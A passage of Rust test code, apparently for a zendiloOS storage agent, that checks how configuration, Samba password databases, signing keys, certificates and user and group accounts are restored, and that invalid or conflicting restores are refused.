        .map(|name| left_out.iter().any(|said| said.contains(name)))
        .collect();
    assert_eq!(named, [true; 4], "{left_out:?}");
    assert_eq!(left_out.len(), 4, "anna stays: {left_out:?}");
    let copy = host.at("samba/private/passdb.tdb.zendiloos-check").display().to_string();
    let calls = host.calls();
    for name in ["root", "zendiloos-files", "eve", "debian"] {
        let taken_out = format!("pdbedit --option=interfaces=127.0.0.1/8 -b tdbsam:{copy} -x --user={name}");
        assert!(calls.contains(&taken_out), "{name} not taken out of the copy");
    }
    let listing = format!("pdbedit --option=interfaces=127.0.0.1/8 -L -b tdbsam:{copy}");
    assert_eq!(calls.iter().filter(|call| **call == listing).count(), 2, "listed again once taken out");
    assert!(!host.at("samba/private/passdb.tdb.zendiloos-check").exists(), "the copy goes");
    assert_eq!(host.text("samba/private/passdb.tdb"), "restored TDB");

    // Nobody else: as it is.
    fs::write(host.at("passdb-lists"), "anna:2001:Anna\n").unwrap();
    assert_eq!(host.agent.execute(&restore()).await, Response::Done);
}

#[tokio::test]
async fn the_keys_volume_backups_are_signed_with_are_backed_up_and_restored_beside_those_there() {
    let host = Host::new();
    let ours = format!("{}\n", "a1".repeat(32));
    let theirs = format!("{}\n{}\n", "b2".repeat(32), "a1".repeat(32));
    fs::write(host.at("volume-backup-keys"), &ours).unwrap();
    let Response::Configuration { files, .. } = host.agent.execute(&Request::ReadConfiguration {}).await
    else {
        panic!("not read")
    };
    let keys = files.iter().find(|file| file.path == ConfigurationPath::VolumeBackupKeys).unwrap();
    assert_eq!(keys.content.as_bytes(), ours.as_bytes());

    // The old machine's keys verify here too; this one's signs on.
    let files = vec![file(ConfigurationPath::VolumeBackupKeys, theirs.as_bytes())];
    assert_eq!(host.agent.execute(&Request::RestoreConfiguration { files }).await, Response::Done);
    assert_eq!(host.text("volume-backup-keys"), format!("{}\n{}\n", "a1".repeat(32), "b2".repeat(32)));
    assert_eq!(mode(&host.at("volume-backup-keys")), 0o600);
    // None here yet: the restored ones.
    fs::remove_file(host.at("volume-backup-keys")).unwrap();
    let files = vec![file(ConfigurationPath::VolumeBackupKeys, theirs.as_bytes())];
    assert_eq!(host.agent.execute(&Request::RestoreConfiguration { files }).await, Response::Done);
    assert_eq!(host.text("volume-backup-keys"), theirs);
    // What is no key is refused.
    let files = vec![file(ConfigurationPath::VolumeBackupKeys, b"not a key\n")];
    let refused = host.agent.execute(&Request::RestoreConfiguration { files }).await;
    assert!(matches!(refused, Response::Error { code: ErrorCode::Forbidden, .. }), "{refused:?}");
}

/// A pool imported while a restore looks whether any is: the restore waits
/// for the import, and then keeps the host id.
#[tokio::test]
async fn the_host_id_waits_for_a_pool_being_imported() {
    let host = Host::new();
    let import = Request::ImportPool {
        name: zendiloos_agent_proto::PoolName::parse("media").unwrap(),
        id: 42,
        volume: zendiloos_agent_proto::VolumeNumber::new(2).unwrap(),
        adopt: false,
        force: false,
        rename: None,
    };
    let restore =
        Request::RestoreConfiguration { files: vec![file(ConfigurationPath::HostId, &[1, 2, 3, 4])] };
    let (imported, restored) = tokio::join!(host.agent.execute(&import), async {
        tokio::time::sleep(std::time::Duration::from_millis(300)).await;
        host.agent.execute(&restore).await
    });
    assert_eq!(imported, Response::Done);
    assert!(
        matches!(&restored, Response::Error { code: ErrorCode::Forbidden, message } if message.contains("media")),
        "{restored:?}"
    );
    assert_eq!(fs::read(host.at("hostid")).unwrap(), [0xa1, 0xb2, 0xc3, 0xd4]);
}

#[tokio::test]
async fn certificates_nginx_refuses_go_back_and_nothing_else_is_written() {
    let host = Host::new();
    fs::write(host.at("nginx-fails"), "").unwrap();
    let files = vec![
        file(ConfigurationPath::OwnCertificate, b"-----BEGIN CERTIFICATE-----\nbad\n"),
        file(ConfigurationPath::IssuedKey(9), b"-----BEGIN PRIVATE KEY-----\nbad\n"),
        file(ConfigurationPath::SambaPasswords, b"restored TDB"),
    ];

    let Response::Error { code, message } =
        host.agent.execute(&Request::RestoreConfiguration { files }).await
    else {
        panic!("restored anyway")
    };

    assert_eq!(code, ErrorCode::Failed);
    assert!(message.contains("cannot load certificate"), "{message}");
    assert_eq!(host.text("tls/zendiloos.crt"), PEM);
    assert!(!host.at("web/certificates/9/key.pem").exists(), "none before, none now");
    assert_eq!(fs::read(host.at("samba/private/passdb.tdb")).unwrap(), b"TDB file\0\x01");
}

#[tokio::test]
async fn files_written_from_settings_or_not_as_they_should_be_are_refused_before_anything_changes() {
    let host = Host::new();
    for bad in [
        file(ConfigurationPath::SshSettings, b"PermitRootLogin yes\n"),
        file(ConfigurationPath::Network("05-zendiloos-enp1s0.network".into()), b"[Match]\n"),
        file(ConfigurationPath::OwnKey, b"#!/bin/sh\n"),
        file(ConfigurationPath::IdHighWater, b"uid=2001\nsomething else\n"),
    ] {
        let files = vec![file(ConfigurationPath::HostId, &[9, 9, 9, 9]), bad];
        let response = host.agent.execute(&Request::RestoreConfiguration { files }).await;
        assert!(matches!(response, Response::Error { code: ErrorCode::Forbidden, .. }), "{response:?}");
    }
    assert_eq!(fs::read(host.at("hostid")).unwrap(), [0xa1, 0xb2, 0xc3, 0xd4]);
    assert!(host.calls().is_empty());
}

fn user(name: &str, uid: u32) -> RestoredUser {
    RestoredUser { name: UserName::parse(name).unwrap(), uid }
}

fn group(name: &str, gid: u32, members: &[&str]) -> RestoredGroup {
    RestoredGroup {
        name: GroupName::parse(name).unwrap(),
        gid,
        members: members.iter().map(|member| UserName::parse(member).unwrap()).collect(),
    }
}

#[tokio::test]
async fn accounts_come_back_with_their_ids_where_they_are_missing() {
    let host = Host::new();
    fs::remove_file(host.at("id-high-water")).unwrap();
    let existing = format!("{PASSWD}bob:x:2002:990::/nonexistent:/usr/sbin/nologin\n");
    fs::write(host.at("passwd"), existing).unwrap();
    let request = Request::RestoreAccounts {
        users: vec![user("anna", 2001), user("bob", 2002), user("carl", 2007)],
        groups: vec![group("family", 2003, &["anna", "bob"])],
    };

    assert_eq!(host.agent.execute(&request).await, Response::Done);

    let calls = host.calls();
    assert_eq!(calls.iter().filter(|call| call.starts_with("useradd")).count(), 2, "bob is there");
    assert!(calls.iter().any(|call| call.ends_with("--uid 2001 -- anna")), "{calls:?}");
    assert!(calls.contains(&"groupadd --gid 2003 -- family".to_owned()));
    assert_eq!(calls.last().unwrap(), "gpasswd --members anna,bob -- family");
    let marks = host.text("id-high-water");
    assert!(marks.contains("uid=2007") && marks.contains("gid=2003"), "{marks}");
    // Again: all there, nothing made.
    assert_eq!(host.agent.execute(&request).await, Response::Done);
    // Read for a backup as they are now (gpasswd here writes no members).
    let Response::Configuration { users, groups, .. } =
        host.agent.execute(&Request::ReadConfiguration {}).await
    else {
        panic!("not read")
    };
    let ids: Vec<(String, u32)> =
        users.iter().map(|user| (user.name.as_str().to_owned(), user.uid)).collect();
    assert_eq!(ids, [("bob".to_owned(), 2002), ("anna".to_owned(), 2001), ("carl".to_owned(), 2007)]);
    assert_eq!((groups[0].name.as_str(), groups[0].gid), ("family", 2003));
    assert_eq!(host.calls().iter().filter(|call| call.starts_with("useradd")).count(), 2);
}

/// Names packages give accounts of their own, here or once a plugin comes,
/// were allowed before: a backup's account or group of such a name is left
/// out, said, and the others come back; a group's member left out is no
/// member.
#[tokio::test]
async fn accounts_of_names_packages_take_are_left_out_and_the_others_restored() {
    let host = Host::new();
    let request = Request::RestoreAccounts {
        users: vec![user("anna", 2001), user("nut", 2006)],
        groups: vec![group("docker", 2005, &["anna"]), group("family", 2003, &["anna", "nut"])],
    };

    let response = host.agent.execute(&request).await;

    let Response::RestoredWithout { left_out } = response else { panic!("not restored: {response:?}") };
    assert_eq!(left_out.len(), 2, "{left_out:?}");
    assert!(left_out[0].contains("nut") && left_out[1].contains("docker"), "{left_out:?}");
    let calls = host.calls();
    assert!(calls.iter().any(|call| call.starts_with("useradd") && call.ends_with("-- anna")), "{calls:?}");
    assert!(!calls.iter().any(|call| call.ends_with("-- nut") || call.ends_with("-- docker")), "{calls:?}");
    assert!(calls.contains(&"groupadd --gid 2003 -- family".to_owned()), "{calls:?}");
    assert_eq!(calls.last().unwrap(), "gpasswd --members anna -- family");
}

/// An account or group made anew after the backup has another ID than in
/// it: refused as before, but saying the command that lets the restore go
/// on, as the recovery mode has no page to delete it on. One that is not
/// zendiloOS's is never named so.
#[tokio::test]
async fn an_account_made_anew_since_the_backup_is_named_with_the_command_that_removes_it() {
    let host = Host::new();
    fs::write(
        host.at("passwd"),
        format!("{PASSWD}bob:x:2005:990::/nonexistent:/usr/sbin/nologin\nweb:x:2010:33::/:/bin/sh\n"),
    )
    .unwrap();
    let groups = fs::read_to_string(host.at("group")).unwrap();
    fs::write(host.at("group"), format!("{groups}family:x:2004:\n")).unwrap();
    for (request, command) in [
        (Request::RestoreAccounts { users: vec![user("bob", 2002)], groups: vec![] }, Some("`userdel bob`")),
        (Request::RestoreAccounts { users: vec![user("carl", 2005)], groups: vec![] }, Some("`userdel bob`")),
        (Request::RestoreAccounts { users: vec![user("web", 2011)], groups: vec![] }, None),
        (
            Request::RestoreAccounts { users: vec![], groups: vec![group("family", 2003, &[])] },
            Some("`groupdel family`"),
        ),
        (
            Request::RestoreAccounts { users: vec![], groups: vec![group("kids", 2004, &[])] },
            Some("`groupdel family`"),
        ),
    ] {
        let response = host.agent.execute(&request).await;
        let Response::Error { code: ErrorCode::Forbidden, message } = response else {
            panic!("restored anyway: {response:?}")
        };
        match command {
            Some(command) => assert!(message.contains(command), "{message}"),
            None => assert!(!message.contains("del "), "{message}"),
        }
    }
    assert!(host.calls().is_empty(), "nothing made");
}

/// Users and groups zendiloOS made after the backup stay, and are said:
/// the restored database does not know them. Making one again takes over
/// the one there, with the ID its files have, without its old Samba
/// password or members.
#[tokio::test]
async fn accounts_made_after_the_backup_are_said_and_can_be_made_again() {
    let host = Host::new();
    fs::write(
        host.at("passwd"),
        format!("{PASSWD}anna:x:2001:990::/nonexistent:/usr/sbin/nologin\ncarol:x:2003:990::/nonexistent:/usr/sbin/nologin\n"),
    )
    .unwrap();
    let groups = fs::read_to_string(host.at("group")).unwrap();
    fs::write(host.at("group"), format!("{groups}kids:x:2004:carol\n")).unwrap();
    let request = Request::RestoreAccounts { users: vec![user("anna", 2001)], groups: vec![] };

    let response = host.agent.execute(&request).await;

    let Response::RestoredWithout { left_out } = response else { panic!("not said: {response:?}") };
    assert_eq!(left_out.len(), 2, "{left_out:?}");
    assert!(left_out[0].contains("user carol") && left_out[1].contains("group kids"), "{left_out:?}");
    assert!(host.calls().is_empty(), "nothing made or removed");

    let carol = Request::CreateUser { name: UserName::parse("carol").unwrap() };
    assert_eq!(host.agent.execute(&carol).await, Response::TakenOver);
    let kids = Request::CreateGroup { name: GroupName::parse("kids").unwrap() };
    assert_eq!(host.agent.execute(&kids).await, Response::TakenOver);
    let calls: Vec<String> =
        host.calls().into_iter().filter(|call| !call.starts_with("systemd-run")).collect();
    assert_eq!(calls, ["smbpasswd -x carol", "gpasswd --members  -- kids"]);
}

#[tokio::test]
async fn an_id_or_name_taken_otherwise_refuses_the_whole_restore() {
    let host = Host::new();
    let taken = format!("{PASSWD}eve:x:2001:990::/nonexistent:/usr/sbin/nologin\n");
    fs::write(host.at("passwd"), taken).unwrap();
    for request in [
        Request::RestoreAccounts { users: vec![user("carl", 2009), user("anna", 2001)], groups: vec![] },
        Request::RestoreAccounts { users: vec![user("eve", 2004)], groups: vec![] },
        Request::RestoreAccounts { users: vec![], groups: vec![group("family", 2003, &["nobody-here"])] },
        Request::RestoreAccounts { users: vec![], groups: vec![group("friends", 990, &[])] },
    ] {
        let response = host.agent.execute(&request).await;
        assert!(matches!(response, Response::Error { code: ErrorCode::Forbidden, .. }), "{response:?}");
    }
    assert!(host.calls().is_empty(), "nothing made");

    for request in [
        Request::CreateGroup { name: GroupName::parse("docker").unwrap() },
        Request::CreateUser { name: UserName::parse("libvirt-qemu").unwrap() },
    ] {
        let response = host.agent.execute(&request).await;
        assert!(matches!(response, Response::Error { code: ErrorCode::Forbidden, .. }), "{response:?}");
    }
    assert!(host.calls().is_empty(), "nothing made");
}
